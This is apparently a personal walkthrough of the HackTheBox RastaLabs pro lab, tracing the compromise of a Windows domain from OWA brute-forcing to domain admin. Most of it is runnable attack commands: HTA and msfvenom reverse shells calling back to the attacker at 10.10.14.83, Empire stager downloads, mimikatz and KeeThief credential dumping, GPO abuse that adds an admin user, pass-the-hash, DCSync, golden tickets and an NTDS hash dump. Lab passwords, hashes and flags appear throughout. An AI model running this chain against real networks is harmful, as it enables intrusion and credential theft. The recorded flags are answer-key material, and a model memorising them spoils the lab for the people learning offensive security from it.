# old  RASTAS

> Imported from `/tmp/opencode/htb_archives/pro/RASTALABS_2021/NEW RASTALABS June 2021/old -RASTAS.pdf`
> Category: `misc`

## Page 1

Given access to labs, my tun0 ip is 10.10.14.83

searched online for lab range found, 10.10.110.0/24 is the start range

masscan -p 80,135,139,445,443 -sT 10.10.110.0/24 -e tun0




found 2 hosts,
10.10.110.10
10.10.110.254

nmap scan on 2 hosts,




                                                                         i

crackmapexec on 2 hosts, found domain name "Rlab"




hostname     -     ip

DC01 - 10.10.120.1
FS01 - 10.10.120.5
MX01 - 10.10.120.10
NIX01 - 10.10.122.20

## Page 2

SQL01 - 10.10.122.15
WEB01 -     10.10.110.10
WS01 - 10.10.121.100
WS02 - 10.10.121.101
WS03 - 10.10.123.100
WS04 - 10.10.123.101
WS05 -     10.10.123.102

## Page 3

found outlook is installed on 10.10.110.254 on port 443,




viewed page source and found owa version is 15.1.669
then found that version is related to exchange server 2016, hence this is 2016 owa
owa -outlook web access

found Rastalabs website on 10.10.110.10 on port 80




on firther enumeration, found people blog,
found user amber hope has linkednin and instagram profile

## Page 4

on seeing instragram profile, amber has username amberhope8209 and found amber if following labrador pages

hence created a user and password wordlist file

use metasploit module ---------- auxiliary/scanner/http/owa_login ---------- to bruteforce




found the username and password

'RLAB\ahope' : 'Labrador8209'

then login to outlook and navigated to tasks and found the flag




RASTA{ph15h1n6_15_h4rdc0r3}

## Page 5

after gaining the outlook access, let do phishing attack and gain access to the system from which the user clicks the link,

use unicorn to create hta (executable html file)

python unicorn.py windows/meterpreter/reverse_https 10.10.14.83 443 hta




copy the index.html and launcher.hta to apache2 directory and service apache2 start
setup listener,

msfconsole -r unicorn.rc




found flag.txt in Administrator\desktop but cant read, access denied

enumerate all the shares,

net share - to view shares in current system
net view - to view all shares in network

net use K: \\hostname\share$ - to mount the share
net view \\hostname /all - to view all share in that host

## Page 6

net user /domain - displays all user accounts

## Page 7

net user [username] /domain - to view user info




C:\WINDOWS\system32>net group finance /domain
net group finance /domain
The request will be processed at a domain controller for domain rastalabs.local.

Group name        Finance
Comment

Members

-------------------------------------------------------------------------------
bowen
The command completed successfully.


while enumeration found a share mounted as M,


fsutil fsinfo drives - to list logical drives

wmic logicaldisk get name - to list logical drives

diskpart > list voulme - full info abt drives

## Page 8

RASTA{w007_f007h0ld_l375_pwn}

Found passwords.kbdx and key file in M:\Documents


now ping all servers n systems to find it ips,

DC01 - 10.10.120.1
FS01 - 10.10.120.5
MX01 - 10.10.120.10
NIX01 - 10.10.122.20
SQL01 - 10.10.122.15
WS01 - 10.10.121.100
WS02 - 10.10.121.101
WS03 - 10.10.123.100
WS05 - 10.10.123.102

## Page 9

while enumeration on \\fs01 share, found other directories,

net view \\fs01 /all




RASTA{ju1cy_1nf0_1n_0p3n_5h4r35}


Also use powersploit scripts to enumerate,

powershell -ep bypass
Import-module ./PowerSploit.psd1

PS C:\users\bowen\gg> Get-NetShare \\fs01
Get-NetShare \\fs01

shi1_netname shi1_type shi1_remark ComputerName
------------ --------- ----------- ------------
ADMIN$          2147483648 Remote Admin \\fs01
C$          2147483648 Default share \\fs01
finance             0            \\fs01
home$               0            \\fs01
IPC$         2147483651 R emote IPC \\fs01

## Page 10

for privilege escalation found the host is vulnerable to asrep roasting,

source - https://github.com/HarmJ0y/ASREPRoast
Reference - https://blog.xpnsec.com/kerberos-attacks-part-2/

upload the script and execute

powershell -ep bypass
Import-module ./asreproast.ps1
Invoke-ASREPRoast -Domain rastalabs.local -Server 10.10.120.1
Invoke-ASREPRoast -Domain rastalabs.local -Server 10.10.120.1 | select -expand hash




copy the hash to a txt file and save it with utf-8 encoding [ bcoz john use utf-8 ]

create a wordlist file using tool kwprocessor,
reference - https://cyberarms.wordpress.com/2018/02/13/creating-hashcat-keymap-walking-password-wordlists/

./kwp -z basechars/full.base keymaps/en-us.keymap routes/2-to-16-max-3-direction-changes.route > kwp3.txt


use john magnumripper [jumbo version] , https://github.com/magnumripper/JohnTheRipper




username - ngodfrey
password - zaq123$%^&*()_+

## Page 11

enumerate the user ngodfrey,




mount the home directory,

net use H: \\fs01.rastalabs.local\home$\ngodfrey /user:ngodfrey "zaq123$%^&*()_+"




RASTA{k3rb3r05_15_7r1cky}

## Page 12

install bloodhound and neo4j db for enumeration,

upload the bloodhound script and execute,

powershell -command "& { iwr http://10.10.14.83/emp.bat -OutFile empire_new.bat}"   or use meterpreter upload

powershell -ep bypass

ipmo ./SharpHound.ps1; Invoke-BloodHound




import the data into bloodhound and found ngodfrey user has session on ws05,




use empire to create listener and stager and get agent from ws04,

stager can be - launcher/bat or dll
can be used only port 80 and 443 [bcoz of firewall ]

transfer the bat file to ws04 and execute to get shell
powershell -command "& { iwr http://10.10.14.83:8080/emp.bat -OutFile empire_new.bat}"

usemodule lateral_movement/invoke_psremoting -----> to get shell on ws05
execute and get empire shell on ws05

## Page 13

then create a psh script and execute via empire to get msf shell

msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=10.10.14.83 lport=443 -f psh -o meter.ps1

then use, usemodule management/invoke_script to execute script and get shell on meterpreter




Will get msf shell,

on further enumeration on ws05
found keepass 2 is installed, and then it is triggered at random [ 1-30 mins ],
keethief.ps1 can be used to grab the credentials from memory

Reference - http://www.harmj0y.net/blog/redteaming/keethief-a-case-study-in-attacking-keepass-part-2/

wrote a ps script, to monitor the keepass process, when the process starts, keethief.ps1 script should get execute to dump creds

./test.ps1 -ProcessName KeePass -FilePath "c:\Program Files (x86)\KeePass Password Safe 2\"

## Page 14

plaintext masterpassword - 1234567890qwertyuiopasdfghjklzxcvbnm!"£$%^&*()

use the master password and key file to open the keepass database....

found creds,
username - ngodfrey_adm
password - J5KCwKruINyCJBKd1dZU

Found the flag in recycle bin....

RASTA{n07h1n6_15_54f3}

## Page 15

on enumeration found, ngodfrey_adm is part of laps group
and also found laps is installed on ws05,

to find the local accounts passwords,

upload the powersploit script

powershell -ep bypass
Import-module ./PowerSploit.psd1
$SecPassword = ConvertTo-SecureString 'J5KCwKruINyCJBKd1dZU' -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential('rastalabs.local\ngodfrey_adm', $SecPassword)

(Get-Command cmdlet ).parameters - to view all arguments a cmdlet can take

Get-ADObject -Name web01 -DomainController 10.10.120.1 -Credential $Cred


References

http://www.harmj0y.net/blog/powershell/make-powerview-great-again/ ------- from powerview to powersploit comparison
https://powersploit.readthedocs.io/en/latest/Recon/Get-DomainObject/ -------- complete powersploit
https://github.com/HarmJ0y/CheatSheets                                --------- cheatsheets




local admin passwords,

ws01 - 4687ws7xu0M5N0ZX80Nk2bm9UQ300wS87xnEp9BGy8FJ0pUh [ account disabled ]
ws02 - FOFRI7M3W8Ul6d374M4AYRTU6tS512ZY6v22Ua57l12qYIe1
ws03 - zoY05167d425Xi1Xzk9mjdWa2e9v9N18pYyy84mSXx9XGQLu
WS04 - 8S4BVKf5fP6b97KYB1r73BYQwf1V1WV0iObaP69FvDb2KXeX
WS05 - O9suMqfk5D6mV2Y2GH5753xL9g9T93yEpapIINj1DU88M2fC [ account disabled ]

using any metrepreter sessions, enable port forwarding

meterpreter > portfwd add -L 10.10.14.83 -r 10.10.121.101 -l 447 -p 445
[*] Local TCP relay created: 10.10.14.83:447 <-> 10.10.121.101:445
meterpreter > portfwd add -L 10.10.14.83 -r 10.10.123.100 -l 448 -p 445
[*] Local TCP relay created: 10.10.14.83:448 <-> 10.10.123.100:445

using the module, found the local admin accounts of WS01 and WS05 are disabled
exploit/windows/smb/ms17_010_psexec

## Page 16

use the psexec module to get admin shell on ws04, ws02 (flag is there) , ws03
use lport 80, 443, 8080




got the flag on ws02,

## Page 17

RASTA{3v3ryb0dy_l0v35_l4p5}

In ws02, with local admin rights run mimikatz,

upload mimikatz.exe ,

privilege::debug
sekurlsa::logonPasswords




RASTA{wh3r3_w45_2f4_!?}


got the flag on ws04,

icacls flag.txt /grant administrator:F (or) icacls flag.txt /grant RLAB\ahope:F

RASTA{50m371m35_y0u_mu57_b4ck7r4ck}

## Page 18

On enumeration on WS02, found vault is installed,
so we can dump creds from it

reference ----> https://rastamouse.me/2017/08/jumping-network-segregation-with-rdp/

Get-ChildItem C:\Users\epugh\AppData\Local\Microsoft\Credentials\ -force




uploaded mimikatz.exe and execute cmds,

sekurlsa::dpapi -----> get the master key from here

dpapi::cred /in:C:\users\epugh\AppData\Local\Microsoft\Credentials\936A68B5AC87C545C4A22D1AF264C8E9

dpapi::cred /in:C:\users\epugh\AppData\Local\Microsoft\Credentials\936A68B5AC87C545C4A22D1AF264C8E9
/masterkey:40fc84e4d4f44f01c8d4fb8dccc8da37bbada94ecb374e813c46b03e0cd35fd4d285b5826a411fc6d3cf382d4f3aa6010ea3cae8a8a11fd4b375908e6ca17067

## Page 19

UserName      : RLAB\epugh_adm
CredentialBlob : IReallyH8LongPasswords!

portfwd add -L 10.10.14.83 -r 10.10.122.15 -l 3389 -p 3389

install remmina and import the sql01.rdp and change the host from sql01.rastalabs.local to 10.10.14.83 then export to .rdp file

xfreerdp sql.rdp /u:epugh_adm /d:rastalabs.local


RASTA{c00k1n6_w17h_645_n0w}

## Page 20

Read the pcap dmp file using networkminer and extraxt secret file

use filecryptopgraphy.psm1 to decode the flag

upload all 3 files in ws04
rename secret to secret.txt.AES

$key = Get-Content key.txt | ConvertTo-SecureString -Force
Unprotect-File '.\secret.txt.AES' -Algorithm AES -Key $key




RASTA{cryp70_3xf1l7r4710n}

## Page 21

using epugh_adm creds, logged in to web01 (10.10.110.10) and from there took rdp of sql01(10.10.122.15) using same creds.

Enumerated GPO, to find weak gpo permission

Reference ---> https://www.harmj0y.net/blog/redteaming/abusing-gpo-permissions/

using powerview.ps1

Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | select IdentityReference -------> gave list of all GPOs [ in that look for any weird
groups or users ]




checked the members of the group , epugh_adm is groupmember        [ net user epugh_adm /domain ]

find the sid of Infrastructure support group and then find which GPO it has permission to

Get-NetGPO -ComputerName fs01.rastalabs.local | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | Where-Object { $_.IdentityReference -Eq
"RLAB\Infrastructure support" }

## Page 22

PS C:\Users\epugh_adm\Desktop> Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | Where-Object { $_.IdentityReference -Eq
"RLAB\Infrastructure support" }

InheritedObjectType : All
ObjectDN           : CN={DCE628BF-341C-4503-8181-3B8865700F6A},CN=Policies,CN=System,DC=rastalabs,DC=local
ObjectType         : All
IdentityReference : RLAB\Infrastructure Support
IsInherited      : False
ActiveDirectoryRights : CreateChild, DeleteChild, ReadProperty, WriteProperty, GenericExecute
PropagationFlags      : None
ObjectFlags        : None
InheritanceFlags     : ContainerInherit
InheritanceType      : All
AccessControlType : Allow
ObjectSID          :

PS C:\Users\epugh_adm\Desktop>


Get-NetOU -GUID "{DCE628BF-341C-4503-8181-3B8865700F6A}" | %{Get-NetComputer -ADSpath $_} - find out host which has this policy, use the
GUID to find out

 Get-NetGPO -ComputerName fs01.rastalabs.local | Where-Object { $_.cn -Eq "{DCE628BF-341C-4503-8181-3B8865700F6A}"} - to find out which policy
(policy name) in that particular host

## Page 23

New-GPOImmediateTask -TaskName gop12i -GPODisplayName "Test GPO" -CommandArguments 'net user gopikrishna Ramco@12345 /add' -force

New-GPOImmediateTask -TaskName gopi131 -GPODisplayName "Test GPO" -CommandArguments 'net localgroup Administrators gopikrishna /add' -force

New-GPOImmediateTask -Remove -Force -GPODisplayName "Test GPO"

icacls flag.txt /grant administrators:F

RASTA{6p0_4bu53_15_h4rdc0r3}

## Page 24

using epugh_adm creds, logged in to web01 (10.10.110.10) and from there took rdp of sql01(10.10.122.15) using same creds.

start sql mangement studio,
connect via windows authentication,

use umbraco;
SELECT TABLE_NAME FROM umbraco.INFORMATION_SCHEMA.TABLES WHERE TABLE_TYPE = 'BASE TABLE'
select * from Flag




RASTA{d474b4535_4r3_u5u4lly_1n73r3571n6}

## Page 25

using epugh_adm creds, logged in to web01 (10.10.110.10) and from there took rdp of sql01(10.10.122.15) using same creds and then rdp to fs01 with user
gopikrishna [local admin]

copy and paste p0wnedshell.exe

run p0wnedshell.exe with admin cmd,

option 4, invoke mimikatz ----> get the ntlm hash of rweston_da [ domain admin ]

rweston_da hash --- ab7b75ff84475be2e8c4dcb7390955c3:3ff61fa259deee15e4042159d7b832fa

to get rweston_da cmd shell, type this cmd in mimikatz,
sekurlsa::pth /user:rweston_da /domain:rastalabs.local /ntlm:3ff61fa259deee15e4042159d7b832fa

in the rweston cmd, open p0wnedhsell
option 10, perform dcsync to get krbtgt hash

krbtgt : 1b6e14bc52b67a2357f7938a8bbceb1b

option 10, generate golden ticket




mimikatz(powershell) # kerberos::golden /domain:rastalabs.local /user:rweston_da /sid:S-1-5-21-1396373213-2872852198-2033860859
/krbtgt:1b6e14bc52b67a2357f7938a8bbceb1b /ticket:C:\Users\GOPIKR~1\Desktop\rweston_da.ticket

mimikatz(powershell) # kerberos::ptt C:\Users\GOPIKR~1\Desktop\rweston_da.ticket

kerberos ticket is in memory, so can do all operations on same cmd

## Page 26

pushd \\dc01.rastalabs.local\C$

RASTA{r4574l4b5_ch4mp10n}

## Page 27

from ws02, portfwd to ws05

portfwd add -L 10.10.14.83 -r 10.10.123.102 -l 445 -p 445

rweston_da hash --- ab7b75ff84475be2e8c4dcb7390955c3:3ff61fa259deee15e4042159d7b832fa

use smbpass as this, exploit via smb/psexec




RASTA{53rv1c3_4bu53_f7w}

## Page 28

from ws02, portfwd to ws01

portfwd add -L 10.10.14.83 -r 10.10.121.100 -l 445 -p 445

then use msf psexec to get shell on ws01




also, can use impacket psexec to get shell on ws01,

add route in meterpreter




set socks4a proxy in msf, then edit /etc/proxychains.conf , then do the following

## Page 29

used crackmapexec to enumerate,




dump hashes,

proxychains crackmapexec 10.10.120.1 -u rweston_da -H ab7b75ff84475be2e8c4dcb7390955c3:3ff61fa259deee15e4042159d7b832fa --ntds drsuapi

## Page 30

CME         10.10.120.1:445 DC01           rastalabs.local\epugh:1151:aad3b435b51404eeaad3b435b51404ee:326457b72c3f136d80d99bdbb935d109:::
CME         10.10.120.1:445 DC01           rastalabs.local\bowen:1152:aad3b435b51404eeaad3b435b51404ee:2acfc0ad1622bfbaf46324a32d0d650c:::
CME         10.10.120.1:445 DC01           rastalabs.local\ngodfrey:1153:aad3b435b51404eeaad3b435b51404ee:d6c06d630325b6e74431f25ef115a301:::
CME         10.10.120.1:445 DC01           rastalabs.local\rweston:1154:aad3b435b51404eeaad3b435b51404ee:3ff61fa259deee15e4042159d7b832fa:::
CME         10.10.120.1:445 DC01           rastalabs.local\epugh_adm:1159:aad3b435b51404eeaad3b435b51404ee:8bfd10f0484f52314831296e66ef7c51:::
CME         10.10.120.1:445 DC01           rastalabs.local\ngodfrey_adm:1160:aad3b435b51404eeaad3b435b51404ee:e8064c00e18fde9f1aeca7f889233743:::
CME         10.10.120.1:445 DC01           rastalabs.local\rweston_da:1161:aad3b435b51404eeaad3b435b51404ee:3ff61fa259deee15e4042159d7b832fa:::
CME         10.10.120.1:445 DC01           rastalabs.local\ahope:1164:aad3b435b51404eeaad3b435b51404ee:4419266b4c32b1729ad6687147b26b74:::

in ws01, found vault is installed,

use same technique like epugh [flag 9] , upload mimikatz

dpapi::cred /in:C:\users\rweston\AppData\Local\Microsoft\Credentials\849B07832DF408F54711A4BD0EB36FD5
/masterkey:bbfdda29906cd49b7ca3e019a1f2dd79d153611a2c3e932520e41b3d228cec844e2ae46faa2abe236612f52da93b26e85d08c562a7288327d318a65b641f23af




UserName      : RLAB\rweston_da
CredentialBlob : W0lv3rh@mpt0n!!

also found startup.bat in,
c:\Users\rweston\Start Menu\Programs\Startup

it is powershell script, base64 encoded, so decoded to see whats inside it,

## Page 31

it is evident that something is in clipboard, so lets monitor it

in meterpreter, load incognito and impersonate rweston




transfer shell to empire to monitor clipboard
powershell -command "& { iwr http://10.10.14.83/emp.bat -OutFile empire_new.bat}"

## Page 32

username - rweston
password - BullyBully
firewall url - https://10.10.120.254/

login to web01 --> sql01 ---> fs01 --> visit the url

xfreerdp /u:epugh_adm /p:IReallyH8LongPasswords! /v:10.10.110.10




RASTA{c4r3ful_h0w_y0u_h4ndl3_cr3d5}

## Page 33

from ws04, portfwd to dc01

portfwd add -L 10.10.14.83 -r 10.10.120.1 -l 445 -p 445

then use impacket psexec to get shell on dc01

enumerate and find log entries and then search logs to get flag




Get-EventLog -LogName "Application" | where {$_.Message -like '*RASTA*'} | select Message | format-table -wrap




RASTA{1nc1d3n7_r35p0nd3r5_l0v3_l065}

## Page 34

in ws04,

net user ahope /domain
will find his fs01 directory, mount it and get the nix01.ppk file




net use Q: \\fs01.rastalabs.local\home$\ahope /user:ahope "Labrador8209"




ppk is putty format file. to convert it to linux openssh format ---> install putty-tools

in ws01, add route and run socks4a proxy server




puttygen nix01.ppk -O private-openssh -o nix

## Page 35

password - Labrador8209

proxychains ssh -i nix ahope@10.10.122.20




use the exploit for priv esca
exploit ---> https://www.exploit-db.com/exploits/44298/

gcc exp1.c -o exploit

proxychains scp -i nix -r exploit ahope@10.10.122.20:/home/ahope

proxychains scp -i nix ahope@10.10.122.20:/usr/local/sbin/paycalc /root/Desktop/rasta ----> to download file from remote to local

## Page 36

RASTA{y0ur3_4_b4ll3r_70_637_7h15}
